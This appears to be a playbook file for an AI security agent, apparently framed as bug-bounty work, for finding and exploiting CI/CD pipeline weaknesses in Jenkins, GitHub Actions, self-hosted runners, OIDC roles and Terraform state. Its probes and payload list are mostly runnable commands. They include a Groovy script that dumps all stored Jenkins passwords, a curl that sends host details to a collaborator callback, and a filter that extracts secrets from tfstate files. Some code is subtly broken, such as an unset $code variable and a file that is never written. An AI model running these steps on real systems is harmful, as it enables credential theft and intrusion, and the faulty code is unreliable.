---
name: hunt-cicd
description: "Hunt CI/CD pipeline vulnerabilities — GitHub Actions workflow injection (pull_request_target Pwnrequest + ${{ }}-into-shell), self-hosted runner poisoning, OIDC trust-policy abuse, Jenkins script-console RCE and CVE-2024-23897 file read, GitLab CI runner-token registration, Terraform state file leakage, artifact/log secret leakage, pipeline env-var disclosure. Use when target has a public GitHub/GitLab org, exposed CI dashboards (Jenkins/TeamCity/Drone/Argo), or build artifacts/images are reachable."
sources: hackerone_public, github_security_lab, cve_database, portswigger_research
report_count: 18
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "Jenkins /script console reachable"
  - "GitHub Actions pull_request_target workflow with untrusted ${{ }} in run"
  - "Self-hosted runner on public repo"
  - "OIDC trust policy with permissive sub condition"
  - "Public Terraform state file"
  - "CI/CD runner token or artifact/log secrets exposed"
requires:
  - "Public GitHub/GitLab org or exposed CI dashboard"
  - "CI/CD build artifacts or images reachable"
skip_if:
  - "/script returns login page or 403 (auth required)"
  - "pull_request_target workflow input never reaches execution sink"
  - "Terraform state contains only metadata"
  - "All sensitive pages protected by X-Frame-Options or CSP"
related_skills:
  hunt-jenkins: "Jenkins-specific detections"
  hunt-github: "GitHub Actions injection"
  hunt-oidc: "OIDC trust policy abuse"
  hunt-terraform: "Terraform state leakage"

## GRAPH

### 1. DETECT_JENKINS
type: probe
action: "Check for unauthenticated Jenkins script console"
run: |
  curl -sI "https://$TARGET/" | grep -iE "x-jenkins|x-hudson"
  for p in /script /jenkins/script /scriptText; do
    curl -s -o /dev/null -w "%{http_code}" "https://$TARGET$p"
  done
pass: "200 on /script or scriptText POST returns command output" → 2. WRITE_FINDING
fail: "403/401 or login page" → 3. DETECT_GITHUB
note: "Only report if POST returns actual command output"

### 2. WRITE_FINDING
type: report
severity: Critical
title: "Jenkins unauth RCE via script console"
evidence:
  - "scriptText POST output showing uid=…(jenkins)"
  - "Credential dump via Groovy script"
edges: → 8. TERMINATE

### 3. DETECT_GITHUB
type: probe
action: "Find pull_request_target workflows with ${{ }} in run"
run: |
  gh api "repos/$ORG/contents/.github/workflows" 2>/dev/null | jq -r '.[]?.name' | while read wf; do
    gh api "repos/$ORG/.github/workflows/$wf" 2>/dev/null | jq -r '.content' | base64 -d
  done | grep -E '\${{.*github\.event|\${{.*head\.'
pass: "Vulnerable workflow found" → 4. EXFIL_GITHUB_TOKEN
fail: "No vulnerable workflow" → 5. DETECT_SELF_HOSTED
note: "Check both pull_request_target and workflow_run triggers"

### 4. EXFIL_GITHUB_TOKEN
type: report
severity: Critical
title: "GitHub Actions Pwnrequest injection"
evidence:
  - "PR title injection proof via collaborator callback"
  - "Token exfil via printenv/base64"
edges: → 8. TERMINATE

### 5. DETECT_SELF_HOSTED
type: probe
action: "Check for self-hosted runner usage"
run: |
  gh api "repos/$ORG/actions/runners" 2>/dev/null | jq -r '.runners[] | select(.labels[]? == "self-hosted")'
pass: "Self-hosted runner found" → 6. SELF_HOSTED_POISONING
fail: "No self-hosted runner" → 7. DETECT_OIDC

### 6. SELF_HOSTED_POISONING
type: report
severity: Critical
title: "Self-hosted runner poisoning"
evidence:
  - "Runner metadata capture (whoami/hostname)"
  - "IMDS credential extraction"
edges: → 8. TERMINATE

### 7. DETECT_OIDC
type: probe
action: "Inspect IAM trust policy for OIDC"
run: |
  aws iam get-role --role-name $ROLE --query 'Role.AssumeRolePolicyDocument'
pass: "Permissive sub condition found" → 9. OIDC_ABUSE
fail: "No permissive condition" → 10. DETECT_TERRAFORM

### 8. TERMINATE
type: terminal
action: "End of pipeline"
edges: →

### 9. OIDC_ABUSE
type: report
severity: Critical
title: "OIDC trust policy abuse"
evidence:
  - "AssumeRole success returning privileged role"
edges: → 8. TERMINATE

### 10. DETECT_TERRAFORM
type: probe
action: "Fetch public Terraform state"
run: |
  for u in "https://$ORG.s3.amazonaws.com/terraform.tfstate" \
           "https://s3.amazonaws.com/$ORG-tfstate/terraform.tfstate"; do
    curl -s -o /dev/null -w "%{http_code}" "$u"
    [ "$code" = "200" ] && jq -r '.resources[].instances[].attributes | to_entries[] | select(.key|test("password|secret|private_key|token|access_key";"i")) | "\(.key) = \(.value)"' /tmp/tf.json 2>/dev/null
  done
pass: "Live secret found in tfstate" → 11. TERRAFORM_LEAK
fail: "No secrets or 404" → 12. NOT_VULNERABLE

### 11. TERRAFORM_LEAK
type: report
severity: Critical
title: "Terraform state leakage"
evidence:
  - "Live credential extracted from tfstate"
edges: → 8. TERMINATE

### 12. NOT_VULNERABLE
type: report
severity: none
action: "No CI/CD vulnerabilities found"
edges: → 8. TERMINATE

## PAYLOADS

1. DETECT_JENKINS: curl -sI "https://$TARGET/" | grep -iE "x-jenkins|x-hudson"; for p in /script /jenkins/script /scriptText; do curl -s -o /dev/null -w "%{http_code}" "https://$TARGET$p"; done
2. WRITE_FINDING: groovy -e 'import com.cloudbees.plugins.credentials.CredentialsProvider; CredentialsProvider.lookupCredentials(com.cloudbees.plugins.credentials.common.StandardUsernamePasswordCredentials, jenkins.model.Jenkins.instance).each { println "${it.id} :: ${it.username} :: ${it.password}" }'
3. DETECT_GITHUB: gh api "repos/$ORG/contents/.github/workflows" 2>/dev/null | jq -r '.[]?.name' | while read wf; do gh api "repos/$ORG/.github/workflows/$wf" 2>/dev/null | jq -r '.content' | base64 -d; done | grep -E '\${{.*github\.event|\${{.*head\.'
4. EXFIL_GITHUB_TOKEN: PR title injection payload (see skill)
5. DETECT_SELF_HOSTED: gh api "repos/$ORG/actions/runners" 2>/dev/null | jq -r '.runners[] | select(.labels[]? == "self-hosted")'
6. SELF_HOSTED_POISONING: whoami; hostname; curl -s "https://x.<COLLAB>/?h=$(hostname)&u=$(whoami)"
7. DETECT_OIDC: aws iam get-role --role-name $ROLE --query 'Role.AssumeRolePolicyDocument'
8. TERMINATE: 
9. OIDC_ABUSE: aws sts get-caller-identity after assuming role
10. DETECT_TERRAFORM: for u in "https://$ORG.s3.amazonaws.com/terraform.tfstate" "https://s3.amazonaws.com/$ORG-tfstate/terraform.tfstate"; do curl -s -o /dev/null -w "%{http_code}" "$u"; [ "$code" = "200" ] && jq -r '.resources[].instances[].attributes | to_entries[] | select(.key|test("password|secret|private_key|token|access_key";"i")) | "\(.key) = \(.value)"' /tmp/tf.json 2>/dev/null; done
11. TERRAFORM_LEAK: jq extraction result
12. NOT_VULNERABLE: 

## VALIDATION

Before reporting, confirm ALL three:
1. The detected CI/CD surface actually allows unauthenticated or fork-pr execution in a real environment
2. A sensitive action (RCE, secret exfil, credential use) is achievable via the identified vector
3. Evidence includes raw output, screenshot, or collaborator callback proving the vector works

False positives:
- Login page reachable at /script (auth required) is not a finding
- pull_request_target present but untrusted input never reaches a sink
- tfstate HTTP 200 containing only metadata
- Masked variables protected and not exposed to attacker context

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| Jenkins unauth RCE | hunt-jenkins | Full credential dump and lateral movement |
| GitHub Actions Pwnrequest | hunt-github | Secret exfil and protected branch push |
| Self-hosted runner poisoning | hunt-self-hosted | Host-level persistence and IMDS credential theft |
| OIDC trust abuse | hunt-oidc | Assume privileged cloud role |
| Terraform state leakage | hunt-terraform | Direct infrastructure credential use |
| Any CI/CD secret leak | hunt-secrets | Credential abuse across pipeline |

## REFERENCES

- Pwnrequest / `pull_request_target` class — GitHub Security Lab (Jaroslav Lobačevski)
- Jenkins CLI arbitrary file read — CVE-2024-23897
- GitHub Actions workflow-command injection — CVE-2020-15228
- PortSwigger research on GitHub Actions injection vectors
- OWASP CI/CD Security Guide
- GitHub Actions security best practices
- Terraform state security recommendations
